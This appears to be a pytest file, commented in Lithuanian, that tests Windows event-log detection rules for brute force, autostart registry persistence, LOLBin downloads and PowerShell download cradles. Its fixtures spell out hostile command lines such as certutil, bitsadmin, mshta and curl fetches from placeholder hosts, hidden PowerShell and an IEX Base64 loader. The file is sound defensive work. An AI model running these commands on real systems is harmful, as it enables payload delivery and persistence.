"""
Windows taisyklių testai: WinEvent parseris ir kiekviena taisyklė (teigiamas + neigiamas)
prieš golden fixtures (Alloy loki.source.windowsevent formatas).
"""
from __future__ import annotations

import datetime
import json
import time
from pathlib import Path
from xml.sax.saxutils import escape

import pytest

import attack_catalog
from tests.fake_loki import FakeLoki, event_ids
from windows_rules import WindowsRuleDetector, parse_event

GOLDEN = {c["name"]: c for c in json.loads(
    (Path(__file__).parent / "fixtures" / "windows" / "windows_golden.json").read_text())["cases"]}
T0 = datetime.datetime(2022, 1, 24, 4, 40, tzinfo=datetime.timezone.utc)


def line(name: str) -> str:
    return GOLDEN[name]["line"]


def alerts_for(names: list[str], **kw):
    det = WindowsRuleDetector(FakeLoki([line(n) for n in names]))
    return det.check(now=T0, **kw)


# -- Parser ------------------------------------------------------------------

def test_parse_eventdata_fields():
    ev = parse_event(line("4625_failed_logon"))
    assert ev.event_id == 4625 and ev.channel == "Security"
    assert ev.data["IpAddress"] == "203.0.113.7"
    assert ev.data["TargetUserName"] == "administrator"


def test_parse_eventdata_single_quotes():
    """Alloy v1.20.1 EventData laukus pateikia su viengubomis kabutėmis
    (<Data Name='X'>), ne dvigubomis — parseris turi priimti abi formas."""
    raw = json.dumps({
        "channel": "Security", "computer": "PC1", "event_id": 4720,
        "event_data": "<Data Name='TargetUserName'>eviluser</Data>"
                      "<Data Name='TargetSid'>S-1-5-32-544</Data>"
                      "<Data Name='SubjectUserName'>Lab</Data>",
    })
    ev = parse_event(raw)
    assert ev.data["TargetUserName"] == "eviluser"
    assert ev.data["TargetSid"] == "S-1-5-32-544"
    assert ev.data["SubjectUserName"] == "Lab"


def test_parse_userdata_1102():
    ev = parse_event(line("1102_audit_log_cleared"))
    assert ev.event_id == 1102
    assert ev.data["SubjectUserName"] == "attacker"   # iš UserData, ne EventData


def test_parse_rejects_non_windows():
    assert parse_event("not json") is None
    assert parse_event(json.dumps({"foo": "bar"})) is None


def test_image_name_helper():
    ev = parse_event(line("sysmon1_process_create"))
    assert ev.image_name() == "whoami.exe"


# -- Per-event rules: teigiami ----------------------------------------------

def test_account_created():
    a = alerts_for(["4720_account_created"])
    assert [x.alert_type for x in a] == ["win_account_created"]
    assert a[0].attack_techniques == ["T1136.001"]


def test_account_lockout():
    a = alerts_for(["4740_account_lockout"])
    assert a[0].alert_type == "win_account_lockout"


def test_admin_group_add_detected():
    a = alerts_for(["4732_added_to_administrators"])
    assert a[0].alert_type == "win_admin_group_add"
    assert a[0].attack_techniques == ["T1098"]


def test_audit_log_cleared():
    a = alerts_for(["1102_audit_log_cleared"])
    assert a[0].alert_type == "win_audit_log_cleared"
    assert a[0].attack_techniques == ["T1070.001"]


def test_powershell_download_cradle_detected():
    # IEX (New-Object Net.WebClient).DownloadString(...): vykdymas ir parsiuntimas viename bloke.
    a = alerts_for(["4104_scriptblock_suspicious"])
    assert [x.alert_type for x in a] == ["win_powershell_download"]
    assert a[0].attack_techniques == ["T1059.001", "T1105"]


def test_startup_persistence_detected():
    a = alerts_for(["sysmon11_file_create_startup"])
    assert a[0].alert_type == "win_startup_persistence"


def test_lolbin_network_detected():
    a = alerts_for(["sysmon3_network_connect"])
    assert a[0].alert_type == "win_lolbin_network"
    assert a[0].source_ip == "203.0.113.7"


# -- Per-event rules: neigiami (jokio alerto) -------------------------------

def test_non_admin_group_add_ignored():
    assert alerts_for(["4732_added_to_users_benign"]) == []


def test_benign_powershell_ignored():
    assert alerts_for(["4104_scriptblock_benign"]) == []


def test_benign_file_create_ignored():
    assert alerts_for(["sysmon11_file_create_benign"]) == []


def test_successful_logon_ignored():
    assert alerts_for(["4624_logon_benign"]) == []


# -- Agregacijos taisyklės ---------------------------------------------------

def _failed_logon(ip: str, user: str) -> str:
    return json.dumps({"event_id": 4625, "channel": "Security", "computer": "WIN11-LAB",
                       "event_data": f'<Data Name="TargetUserName">{user}</Data>'
                                     f'<Data Name="IpAddress">{ip}</Data>'})


def test_failed_logon_bruteforce_threshold():
    lines = [_failed_logon("203.0.113.7", "administrator") for _ in range(5)]
    a = WindowsRuleDetector(FakeLoki(lines)).check(now=T0)
    assert a[0].alert_type == "win_failed_logon_bruteforce"
    assert a[0].source_ip == "203.0.113.7"
    assert a[0].details["attempts"] == 5


def test_failed_logon_below_threshold_silent():
    lines = [_failed_logon("203.0.113.7", "administrator") for _ in range(4)]
    assert WindowsRuleDetector(FakeLoki(lines)).check(now=T0) == []


def test_password_spray_distinct_users():
    lines = [_failed_logon("203.0.113.7", f"user{i}") for i in range(5)]
    a = WindowsRuleDetector(FakeLoki(lines)).check(now=T0)
    assert a[0].alert_type == "win_password_spray"
    assert a[0].details["distinct_users"] == 5


def _sysmon1(image: str) -> str:
    return json.dumps({"event_id": 1, "channel": "Microsoft-Windows-Sysmon/Operational",
                       "computer": "WIN11-LAB", "event_data": f'<Data Name="Image">{image}</Data>'})


def test_discovery_burst_detected():
    lines = [_sysmon1(f"C:\\Windows\\System32\\{p}")
             for p in ("whoami.exe", "net.exe", "ipconfig.exe", "systeminfo.exe")]
    a = WindowsRuleDetector(FakeLoki(lines)).check(now=T0)
    assert a[0].alert_type == "win_discovery_burst"
    assert a[0].details["process_count"] == 4


def test_discovery_burst_below_threshold_silent():
    lines = [_sysmon1("C:\\Windows\\System32\\whoami.exe") for _ in range(3)]
    assert WindowsRuleDetector(FakeLoki(lines)).check(now=T0) == []


# -- Katalogas ---------------------------------------------------------------

def test_every_query_is_limited_to_rule_event_ids():
    loki = FakeLoki([])
    WindowsRuleDetector(loki).check(now=T0)
    assert set().union(*map(event_ids, loki.queries)) == {
        "1", "3", "11", "13", "1102", "4104", "4625", "4720", "4732", "4740", "4781"}


def test_every_windows_alert_type_in_catalog():
    win_types = ["win_failed_logon_bruteforce", "win_password_spray", "win_account_lockout",
                 "win_account_created", "win_admin_group_add", "win_audit_log_cleared",
                 "win_suspicious_powershell", "win_discovery_burst", "win_lolbin_network",
                 "win_startup_persistence", "win_autostart_registry", "win_download_tool",
                 "win_powershell_download", "win_account_renamed"]
    for t in win_types:
        assert attack_catalog.techniques_for(t), t


def test_coverage_reports_uncovered_techniques():
    cov = attack_catalog.coverage()
    assert cov["total"] == len(attack_catalog.LAB_TECHNIQUE_SET)
    assert cov["with_rule"] < cov["total"]      # kai kurios technikos sąmoningai be taisyklės
    names = {r["technique"] for r in cov["techniques"] if not r["has_rule"]}
    assert "T1021.001" in names


def test_coverage_detected_from_seen_alert_types():
    cov = attack_catalog.coverage(seen_alert_types={"win_admin_group_add", "ssh_bruteforce"})
    detected = {r["technique"] for r in cov["techniques"] if r["detected"]}
    assert detected == {"T1098", "T1110.001"}


# -- Alloy formato įvykių kūrimas (EventData su viengubomis kabutėmis, XML ekranuotas) --------

SYSMON = "Microsoft-Windows-Sysmon/Operational"
POWERSHELL = "Microsoft-Windows-PowerShell/Operational"
HKCU = "HKU\\S-1-5-21-1111111111-2222222222-3333333333-1001"
CURRENT_VERSION = "\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion"
REG_EXE = "C:\\Windows\\system32\\reg.exe"


def _win(event_id: int, channel: str, **fields: str) -> str:
    data = "".join(f"<Data Name='{k}'>{escape(v)}</Data>" for k, v in fields.items())
    return json.dumps({"event_id": event_id, "channel": channel, "computer": "WIN11-LAB",
                       "event_data": data})


def _registry_set(target: str, details: str = "C:\\Users\\Public\\updater.exe",
                  image: str = REG_EXE, user: str = "WIN11-LAB\\jdoe") -> str:
    fields = {"EventType": "SetValue", "Image": image, "TargetObject": target, "Details": details}
    return _win(13, SYSMON, **fields, **({"User": user} if user else {}))


def _process(image: str, command_line: str, original_name: str = "") -> str:
    return _win(1, SYSMON, Image=image, OriginalFileName=original_name, CommandLine=command_line)


def _scriptblock(text: str) -> str:
    return _win(4104, POWERSHELL, ScriptBlockText=text)


def _types(lines: list[str]) -> list[str]:
    return [a.alert_type for a in WindowsRuleDetector(FakeLoki(lines)).check(now=T0)]


# -- Automatinės paleisties registro raktai (Sysmon 13, T1547.001) ---------------------------

def test_run_key_value_set_is_reported_with_target_and_program():
    target = HKCU + CURRENT_VERSION + "\\Run\\Updater"
    a = WindowsRuleDetector(FakeLoki([_registry_set(target)])).check(now=T0)
    assert [x.alert_type for x in a] == ["win_autostart_registry"]
    assert a[0].attack_techniques == ["T1547.001"]
    assert a[0].source_host == "WIN11-LAB"
    assert "C:\\Users\\Public\\updater.exe" in a[0].description


def test_second_payload_written_to_the_same_run_value_is_a_distinct_alert():
    # Cooldown raktas type:ip:host:details.key — kitas turinys tame pačiame įraše neturi būti nuslopintas.
    target = HKCU + CURRENT_VERSION + "\\Run\\Updater"
    lines = [_registry_set(target, details="C:\\Users\\Public\\a.exe"),
             _registry_set(target, details="C:\\Users\\Public\\b.exe")]
    a = WindowsRuleDetector(FakeLoki(lines)).check(now=T0)
    assert len({x.details["key"] for x in a}) == 2 and all(target in x.details["key"] for x in a)


def test_payloads_that_differ_only_at_the_end_of_a_long_path_are_distinct_alerts():
    target = HKCU + CURRENT_VERSION + "\\Run\\Updater"
    folder = "C:\\Users\\Public\\" + "a" * 90 + "\\"
    lines = [_registry_set(target, details=folder + "one.exe"), _registry_set(target, details=folder + "two.exe")]
    a = WindowsRuleDetector(FakeLoki(lines)).check(now=T0)
    assert len({x.details["key"] for x in a}) == 2


# MITRE ATT&CK T1547.001 aprašyme išvardyti raktai (v2.1).
@pytest.mark.parametrize("target", [
    HKCU + CURRENT_VERSION + "\\RunOnce\\NextRun",
    "HKLM" + CURRENT_VERSION + "\\Run\\calc",
    "HKLM" + CURRENT_VERSION + "\\RunOnceEx\\0001\\Depend\\1",
    "HKLM" + CURRENT_VERSION + "\\RunServices\\svc",
    HKCU + CURRENT_VERSION + "\\RunServicesOnce\\svc",
    HKCU + CURRENT_VERSION + "\\Policies\\Explorer\\Run\\atomictest",
    "HKLM\\SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Run\\app32",
    HKCU + "\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Windows\\Load",
    "HKLM\\System\\CurrentControlSet\\Control\\Session Manager\\BootExecute",
    "hklm\\software\\microsoft\\windows\\currentversion\\run\\lowercase",
])
def test_documented_autostart_keys_are_detected(target):
    assert _types([_registry_set(target)]) == ["win_autostart_registry"]


@pytest.mark.parametrize("target", [
    HKCU + CURRENT_VERSION + "\\Explorer\\User Shell Folders\\Startup",
    "HKLM" + CURRENT_VERSION + "\\Explorer\\Shell Folders\\Common Startup",
])
def test_startup_folder_redirected_elsewhere_is_detected(target):
    assert _types([_registry_set(target, details="C:\\Users\\jdoe\\AppData\\Local\\Temp\\x\\")]) \
        == ["win_autostart_registry"]


STARTUP_TAIL = "\\Microsoft\\Windows\\Start Menu\\Programs\\Startup"


@pytest.mark.parametrize("value, default", [
    ("User Shell Folders\\Startup", "%%USERPROFILE%%\\AppData\\Roaming" + STARTUP_TAIL),   # Sysmon dvigubina %
    ("User Shell Folders\\Startup", "%APPDATA%" + STARTUP_TAIL),
    ("Shell Folders\\Startup", "C:\\Users\\jdoe\\AppData\\Roaming" + STARTUP_TAIL),
    ("User Shell Folders\\Common Startup", "%ProgramData%" + STARTUP_TAIL),
    ("Shell Folders\\Common Startup", "C:\\ProgramData" + STARTUP_TAIL + "\\"),
])
def test_startup_folder_set_to_its_default_location_is_ignored(value, default):
    target = HKCU + CURRENT_VERSION + "\\Explorer\\" + value
    assert _types([_registry_set(target, details=default)]) == []


@pytest.mark.parametrize("lookalike", [
    "\\\\203.0.113.7\\share" + STARTUP_TAIL,                 # tinklo aplankas su numatytąja pabaiga
    "C:\\Users\\Public\\x\\Start Menu\\Programs\\Startup",
    # išskleistas kelias numatytasis tik rašančio naudotojo aplanke: šias vietas gali sukurti bet kas
    "C:\\Users\\..\\AppData\\Roaming" + STARTUP_TAIL,          # = C:\AppData\Roaming\...
    "C:\\Users\\.\\AppData\\Roaming" + STARTUP_TAIL,
    "C:\\Users\\Public\\AppData\\Roaming" + STARTUP_TAIL,
    "C:\\Users\\All Users\\AppData\\Roaming" + STARTUP_TAIL,   # nuoroda į C:\ProgramData
    "C:\\Users\\other\\AppData\\Roaming" + STARTUP_TAIL,
    # nesubalansuotas %: Windows išskleidžia kintamąjį ir palieka % — gaunamas kitas, bet kam sukuriamas aplankas
    "%%ProgramData%%%%" + STARTUP_TAIL,                             # tikra reikšmė %ProgramData%%\..., Sysmon dvigubina
    "%ProgramData%%" + STARTUP_TAIL,
    "%APPDATA%%" + STARTUP_TAIL,
    "%%ProgramData%" + STARTUP_TAIL,
])
def test_startup_folder_redirected_to_a_lookalike_path_is_detected(lookalike):
    target = HKCU + CURRENT_VERSION + "\\Explorer\\User Shell Folders\\Startup"
    assert _types([_registry_set(target, details=lookalike)]) == ["win_autostart_registry"]


def test_expanded_default_startup_folder_without_a_known_writer_is_detected():
    # Senesnis Sysmon nerašo User lauko: tada negalima patikrinti, ar tai rašančio naudotojo aplankas.
    target = HKCU + CURRENT_VERSION + "\\Explorer\\Shell Folders\\Startup"
    line = _registry_set(target, details="C:\\Users\\jdoe\\AppData\\Roaming" + STARTUP_TAIL, user="")
    assert _types([line]) == ["win_autostart_registry"]


@pytest.mark.parametrize("target", [
    "HKLM\\System\\CurrentControlSet\\Services\\EdgeElevation\\ImagePath",     # paslauga, ne paleisties raktas
    HKCU + CURRENT_VERSION + "\\Explorer\\User Shell Folders\\Desktop",        # kitas aplankas
    HKCU + CURRENT_VERSION + "\\Explorer\\StartupApproved\\Run\\OneDrive",     # įjungta/išjungta žyma
    HKCU + "\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Windows\\Device",  # numatytasis spausdintuvas
    "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Userinit",  # T1547.004, ne ši taisyklė
    "HKLM\\SOFTWARE\\Vendor\\CurrentVersion\\RunTime\\x",
])
def test_other_registry_values_are_ignored(target):
    assert _types([_registry_set(target)]) == []


EDGE = "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe"
TEAMS = "C:\\Users\\jdoe\\AppData\\Local\\Microsoft\\Teams\\current\\Teams.exe"
ONEDRIVE_SETUP = "C:\\Users\\jdoe\\AppData\\Local\\Microsoft\\OneDrive\\Update\\OneDriveSetup.exe"
ONEDRIVE_DIR = "C:\\Users\\jdoe\\AppData\\Local\\Microsoft\\OneDrive\\"
PWSH7 = "C:\\Program Files\\PowerShell\\7\\pwsh.exe"
WINWORD = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"


@pytest.mark.parametrize("image, details", [
    # Windows ir Microsoft komponentai vietose, kur rašyti gali tik administratorius
    (EDGE, f'"{EDGE}" --no-startup-window --win-session-start'),
    ("C:\\Program Files\\Microsoft OneDrive\\Update\\OneDriveSetup.exe",
     '"C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe" /background'),
    ("C:\\Program Files\\Windows Defender\\MsMpEng.exe",
     '"%%ProgramFiles%%\\Windows Defender\\MSASCuiL.exe"'),
    ("C:\\ProgramData\\Microsoft\\Windows Defender\\platform\\4.18.2001.10-0\\MsMpEng.exe",
     '"%%ProgramFiles%%\\Windows Defender\\MSASCuiL.exe"'),
    ("C:\\WINDOWS\\system32\\devicecensus.exe", "C:\\Windows\\system32\\devicecensus.exe UserCxt"),
    ("C:\\Windows\\system32\\userinit.exe", "ctfmon.exe /n"),
])
def test_autostart_entry_written_by_known_software_is_ignored(image, details):
    target = HKCU + CURRENT_VERSION + "\\Run\\Entry"
    assert _types([_registry_set(target, details=details, image=image)]) == []


@pytest.mark.parametrize("image, details", [
    (PWSH7, "C:\\Users\\Public\\updater.exe"),                                  # interpretatorius iš Program Files
    (WINWORD, "powershell.exe -w hidden -File C:\\Users\\jdoe\\AppData\\Roaming\\x.ps1"),   # makrokomanda
    ("C:\\Program Files\\Foo\\foo.exe", '"C:\\Program Files\\Bar\\bar.exe"'),      # kita programa
    ("C:\\Program Files\\Foo\\foo.exe", '"C:\\Program Files\\Foo\\foo.exe" --tray'),   # nėra išimčių sąraše
    ("C:\\Windows\\system32\\userinit.exe", "C:\\Users\\Public\\updater.exe"),
    (PWSH7, f'"{PWSH7}" -w hidden -c "iex $env:x"'),
    (REG_EXE, "(Empty)"),          # tekstą „(Empty)“ gali įrašyti ir užpuolikas: nuo tuščios reikšmės jis nesiskiria
])
def test_autostart_entry_outside_the_exception_list_is_detected(image, details):
    target = HKCU + CURRENT_VERSION + "\\Run\\Entry"
    assert _types([_registry_set(target, details=details, image=image)]) == ["win_autostart_registry"]


@pytest.mark.parametrize("image, details", [
    # Naudotojo aplanke failą bet kuriuo vardu gali padėti bet kas, todėl nei rašančios programos kelias,
    # nei „savo failo“ įrašas nieko neįrodo: žinomų programų vietas imituojantys įrašai praneša.
    (TEAMS, 'C:\\Users\\jdoe\\AppData\\Local\\Microsoft\\Teams\\Update.exe --processStart "Teams.exe"'),
    ("C:\\Users\\jdoe\\AppData\\Roaming\\Spotify\\Spotify.exe",
     "C:\\Users\\jdoe\\AppData\\Roaming\\Spotify\\Spotify.exe --autostart --minimized"),
    ("C:\\Users\\jdoe\\AppData\\Local\\WebEx\\WebexHost.exe",
     '"C:\\Users\\jdoe\\AppData\\Local\\WebEx\\WebexHost.exe" /daemon /runFrom=autorun'),
    (ONEDRIVE_SETUP, f'"{ONEDRIVE_DIR}OneDrive.exe" /background'),
    (ONEDRIVE_SETUP, f'C:\\Windows\\system32\\cmd.exe /q /c del /q "{ONEDRIVE_DIR}Update\\OneDriveSetup.exe"'),
    ("C:\\Users\\jdoe\\AppData\\Local\\Temp\\OneDriveSetup.exe", "C:\\Users\\Public\\updater.exe"),
])
def test_program_in_a_user_writable_folder_gets_no_exception(image, details):
    target = HKCU + CURRENT_VERSION + "\\Run\\Entry"
    assert _types([_registry_set(target, details=details, image=image)]) == ["win_autostart_registry"]


# -- Failų parsiuntimas sistemos programomis (Sysmon 1, T1105) --------------------------------

SYS32 = "C:\\Windows\\System32\\"
URL = "https://files.example.net/tool.exe"


def test_bitsadmin_transfer_is_reported_with_host_and_command():
    cmd = f"bitsadmin.exe  /transfer job1 /Priority HIGH {URL} C:\\Users\\Public\\tool.exe"
    a = WindowsRuleDetector(FakeLoki([_process(SYS32 + "bitsadmin.exe", cmd)])).check(now=T0)
    assert [x.alert_type for x in a] == ["win_download_tool"]
    assert a[0].attack_techniques == ["T1105"]
    assert a[0].source_host == "WIN11-LAB"
    assert URL in a[0].description and URL in a[0].details["key"]


@pytest.mark.parametrize("image, command_line", [
    (SYS32 + "certutil.exe", f"certutil.exe -urlcache -split -f {URL} tool.exe"),
    (SYS32 + "certreq.exe", "certreq.exe -Post -config https://example.org c:\\windows\\win.ini out.txt"),
    (SYS32 + "IME\\SHARED\\IMEWDBLD.exe", f'"C:\\Windows\\System32\\IME\\SHARED\\IMEWDBLD.exe" {URL}'),
    (SYS32 + "mshta.exe", "mshta.exe http://203.0.113.7/a.hta"),
    (SYS32 + "curl.exe", f"C:\\Windows\\System32\\Curl.exe  -k {URL} -o c:\\users\\public\\tool.exe"),
    (SYS32 + "curl.exe", f"curl.exe {URL} --output tool.exe"),
    (SYS32 + "curl.exe", f"curl -sSLO {URL}"),
    (SYS32 + "curl.exe", f"curl -OJ {URL}"),
    (SYS32 + "curl.exe", f"curl -sSLOk {URL}"),
    (SYS32 + "curl.exe", f"curl -otool.exe {URL}"),
    (SYS32 + "curl.exe", f"curl --output=tool.exe {URL}"),
    (SYS32 + "curl.exe", f"curl -XGET -o tool.exe {URL}"),                 # -X su reikšme, po jos -o
    (SYS32 + "curl.exe", f"curl -HX-Token:abc -o tool.exe {URL}"),
    (SYS32 + "curl.exe", f"curl --remote-name-all {URL}"),
    (SYS32 + "curl.exe", f'curl -H "X-Note: a b" -o "C:\\Users\\Public\\my tool.exe" {URL}'),
    (SYS32 + "printbrm.exe", "PrintBrm.exe -r -f:\\\\fileserver\\drop\\printers.zip -d C:\\Users\\Public\\out"),
    (SYS32 + "makecab.exe", "makecab.exe /F:\\\\fileserver\\drop\\pack.ddf"),
    (SYS32 + "esentutl.exe", "esentutl.exe /y /s\\\\fileserver\\drop\\tool.exe /dC:\\Users\\Public\\tool.exe"),
    # \" komandos eilutėje yra tikra kabutė, ne žodžio riba: tarp dviejų tokių paslėptas -o lieka -o
    (SYS32 + "curl.exe", f'curl.exe -H a\\" -o tool.exe -H b\\" {URL}'),
    # Windows curl „/dev/null" nepažįsta: tai failas \dev\null, jei toks aplankas sukurtas
    (SYS32 + "curl.exe", f"curl.exe -s {URL} -o /dev/null"),
    (SYS32 + "expand.exe", "expand //fileserver/drop/tool.cab C:\\Users\\Public\\tool.cab"),   # UNC su / skyrikliais
    (SYS32 + "expand.exe", "expand \\\\?\\UNC\\fileserver\\drop\\tool.cab C:\\Users\\Public\\tool.cab"),
    (SYS32 + "expand.exe", "expand \\\\files.example.net@SSL\\DavWWWRoot\\tool.cab C:\\Users\\Public\\tool.cab"),
    (SYS32 + "finger.exe", "finger  payload@203.0.113.7"),
    (SYS32 + "replace.exe", "replace.exe \\\\203.0.113.7\\share\\tool.exe C:\\Users\\Public /A"),
    (SYS32 + "expand.exe", "expand \\\\fileserver\\drop\\tool.bat C:\\Users\\Public\\tool.bat"),
    (SYS32 + "esentutl.exe", 'esentutl.exe /y "\\\\fileserver\\drop\\tool.exe" /d C:\\Users\\Public\\tool.exe /o'),
])
def test_download_capable_tools_with_a_remote_source_are_detected(image, command_line):
    assert _types([_process(image, command_line)]) == ["win_download_tool"]


@pytest.mark.parametrize("image, command_line", [
    (SYS32 + "certutil.exe", "certutil.exe -hashfile \\\\nas\\install\\setup.iso SHA256"),  # tik maišos patikra
    (SYS32 + "bitsadmin.exe", "bitsadmin.exe /list /allusers"),
    (SYS32 + "curl.exe", "curl.exe -s https://status.example.net/health"),                   # nieko neišsaugo
    (SYS32 + "curl.exe", 'curl.exe -s -o NUL -w "%{http_code}" https://status.example.net/'),  # būklės patikra
    (SYS32 + "curl.exe", "curl.exe --output=NUL https://status.example.net/"),
    (SYS32 + "curl.exe", "curl.exe -s https://status.example.net/ -o -"),                    # į išvestį
    (SYS32 + "curl.exe", "curl.exe -so- https://status.example.net/"),
    (SYS32 + "curl.exe", "curl.exe -s -o NUL: https://status.example.net/"),
    (SYS32 + "curl.exe", "curl.exe -s -o \\\\.\\NUL https://status.example.net/"),
    (SYS32 + "curl.exe", "curl.exe -XPOST https://hooks.example.net/notify -d ok"),           # -XPOST nėra -o
    (SYS32 + "curl.exe", "curl.exe -HContent-Type:json https://hooks.example.net/notify"),
    (SYS32 + "curl.exe", "curl.exe --output-dir C:\\Temp https://status.example.net/"),      # be -O nieko neišsaugo
    (SYS32 + "curl.exe", "curl.exe -d -o https://hooks.example.net/notify"),                  # „-o“ čia yra -d reikšmė
    (SYS32 + "curl.exe", 'curl.exe -H "X-Note: use -o file" https://hooks.example.net/notify'),
    (SYS32 + "expand.exe", "expand -F:* C:\\\\Drivers\\\\pack.cab C:\\\\Drivers\\\\out"),   # dvigubi skyrikliai
    (SYS32 + "expand.exe", "expand C:/Drivers//pack.cab C:/Drivers/out"),                    # / skyrikliai, ne UNC
    (SYS32 + "expand.exe", "expand \\\\?\\C:\\Drivers\\pack.cab C:\\Drivers\\out"),          # ilgo vietinio kelio forma
    (SYS32 + "replace.exe", "replace.exe http://files.example.net/tool.exe C:\\Tools"),      # URL nėra UNC
    (SYS32 + "finger.exe", "finger"),
    (SYS32 + "replace.exe", "replace.exe C:\\\\build\\\\app.exe C:\\Tools /A"),              # vietinis kelias
    (SYS32 + "expand.exe", "expand C:\\Drivers\\pack.cab -F:* C:\\Drivers\\out"),
    (SYS32 + "hh.exe", "hh.exe \\\\fileserver\\apps\\help\\manual.chm"),                     # žinynas iš bendro aplanko
    (SYS32 + "notepad.exe", f"notepad.exe {URL}"),
    ("C:\\Program Files\\Git\\mingw64\\bin\\git.exe", f"git clone {URL}"),
])
def test_ordinary_tool_use_is_not_reported_as_download(image, command_line):
    assert _types([_process(image, command_line)]) == []


def test_hostile_curl_command_line_does_not_stall_the_cycle():
    # Komandos eilutė — užpuoliko valdomas tekstas (iki ~16 KiB); tikrinimas turi likti tiesinis.
    lines = [_process(SYS32 + "curl.exe", "curl.exe " + hostile)
             for hostile in ("--output" + "=" * 16000, "-" + "o" * 16000 + " nul", "-s" * 8000,
                             "-s " * 5000, '"' + "a " * 8000, '-o"' * 5000, "/a:" * 5000 + "\\\\")]
    started = time.perf_counter()
    WindowsRuleDetector(FakeLoki(lines * 10)).check(now=T0)
    assert time.perf_counter() - started < 0.5


def test_renamed_download_tool_is_recognised_by_its_original_file_name():
    line = _process("C:\\Users\\Public\\svc.exe", f"svc.exe -o tool.exe {URL}", original_name="curl.exe")
    a = WindowsRuleDetector(FakeLoki([line])).check(now=T0)
    assert [x.alert_type for x in a] == ["win_download_tool"]
    assert "curl.exe" in a[0].description and "svc.exe" in a[0].description


# -- PowerShell parsiuntimas (4104, T1059.001 + T1105) ----------------------------------------

def test_powershell_download_alert_describes_the_script_not_a_finished_download():
    # 4104 įrašo scenarijaus tekstą, ne tinklo veiklą: komandos paminėjimas dar nėra atsisiuntimas.
    a = WindowsRuleDetector(FakeLoki([_scriptblock("Get-Help Invoke-WebRequest -Examples")])).check(now=T0)
    assert [x.alert_type for x in a] == ["win_powershell_download"]
    assert "scenarijuje yra atsisiuntimo iš tinklo komanda" in a[0].description
    assert "siunčiasi" not in a[0].description


@pytest.mark.parametrize("script", [
    "Invoke-WebRequest -Uri https://files.example.net/a.zip -OutFile a.zip",
    "iwr -URI https://files.example.net/a.zip -Outfile a.zip",
    "(New-Object Net.WebClient).DownloadFile('https://files.example.net/a.exe', 'a.exe')",
    "Start-BitsTransfer -Source https://files.example.net/a.exe -Destination a.exe",
])
def test_powershell_download_commands_are_mapped_to_ingress_tool_transfer(script):
    a = WindowsRuleDetector(FakeLoki([_scriptblock(script)])).check(now=T0)
    assert [x.alert_type for x in a] == ["win_powershell_download"]
    assert a[0].attack_techniques == ["T1059.001", "T1105"]


def test_obfuscated_powershell_without_download_stays_suspicious_powershell():
    a = WindowsRuleDetector(FakeLoki([_scriptblock(
        "IEX ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($payload)))")])).check(now=T0)
    assert [x.alert_type for x in a] == ["win_suspicious_powershell"]
    assert a[0].attack_techniques == ["T1059.001"]


@pytest.mark.parametrize("script", [
    "Write-Output $kiwright.Count",
    "$iwr = Get-Item C:\\Temp\\a.txt; $iwr.Length",       # kintamasis, ne komanda
    "Get-Report -iwr-mode fast",
])
def test_iwr_as_part_of_another_name_is_not_a_download(script):
    assert _types([_scriptblock(script)]) == []


# -- Žodis „hidden" PowerShell scenarijuje (4104, T1059.001) ------------------------------------

# Windows NetAdapter modulio sugeneruotas kodas: 4104 jį įrašo, kai PowerShell seanse paleidžiama
# Test-NetConnection ar Get-NetAdapter (laboratorijos VM, 2026-11-20, du klaidingi įspėjimai).
NETADAPTER_GENERATED = """\
    [Parameter(ParameterSetName='ByName')]
    [Parameter(ParameterSetName='ByInstanceID')]
    [switch]
    ${IncludeHidden},

    if ($PSBoundParameters.ContainsKey('IncludeHidden') -and (@('ByName', 'ByInstanceID') -contains $PSCmdlet.ParameterSetName )) {
    $__cmdletization_queryBuilder.AddQueryOption('IncludeHidden', ${IncludeHidden})
    }
"""


@pytest.mark.parametrize("script", [
    NETADAPTER_GENERATED,
    "Get-NetAdapter -IncludeHidden | Format-Table Name, Status",
    "$unhidden = $items | Where-Object { -not $_.IsHidden }",
    # Failo vardas, ne paslėptas langas (du laboratorijos atakų rinkinio blokai).
    "Register-ScheduledTask -Xml (Get-Content C:\\AtomicRedTeam\\T1053_05_SCTASK_HIDDEN_ATTRIB.xml | Out-String)",
    "Get-Content C:\\Temp\\hidden_files.txt",
])
def test_hidden_inside_a_longer_name_is_not_suspicious_powershell(script):
    assert _types([_scriptblock(script)]) == []


@pytest.mark.parametrize("script", [
    "Start-Process powershell.exe -WindowStyle Hidden -ArgumentList '-File C:\\Users\\Public\\a.ps1'",
    "powershell.exe -w hidden -File C:\\Users\\Public\\a.ps1",
    "$startInfo.WindowStyle = [System.Diagnostics.ProcessWindowStyle]::Hidden",
    "$startInfo.WindowStyle = 'Hidden'",
    "Start-Process cmd.exe -WindowStyle:Hidden",
    "powershell.exe -W Hidden -File C:\\Users\\Public\\a.ps1",
    "POWERSHELL.EXE -WINDOWSTYLE HIDDEN -FILE C:\\USERS\\PUBLIC\\A.PS1",
])
def test_hidden_as_a_separate_word_stays_suspicious_powershell(script):
    assert _types([_scriptblock(script)]) == ["win_suspicious_powershell"]


# -- Paskyros pervadinimas (Security 4781, T1098) ---------------------------------------------

def test_account_rename_is_reported_with_old_and_new_name():
    line = _win(4781, "Security", OldTargetUserName="Administrator", NewTargetUserName="HaHa_5624",
                SubjectUserName="Lab")
    a = WindowsRuleDetector(FakeLoki([line])).check(now=T0)
    assert [x.alert_type for x in a] == ["win_account_renamed"]
    assert a[0].attack_techniques == ["T1098"]
    assert "Administrator" in a[0].description and "HaHa_5624" in a[0].description


def test_rename_there_and_back_gives_two_distinct_alert_keys():
    there = _win(4781, "Security", OldTargetUserName="Administrator", NewTargetUserName="HaHa_5624")
    back = _win(4781, "Security", OldTargetUserName="HaHa_5624", NewTargetUserName="Administrator")
    a = WindowsRuleDetector(FakeLoki([there, back])).check(now=T0)
    assert len({x.details["key"] for x in a}) == 2


def test_other_account_changes_are_not_reported_as_rename():
    changed = _win(4738, "Security", TargetUserName="jdoe", SubjectUserName="Lab")
    assert _types([changed]) == []


# -- Tankūs registro įvykiai ir 5000 eilučių riba ------------------------------------------------

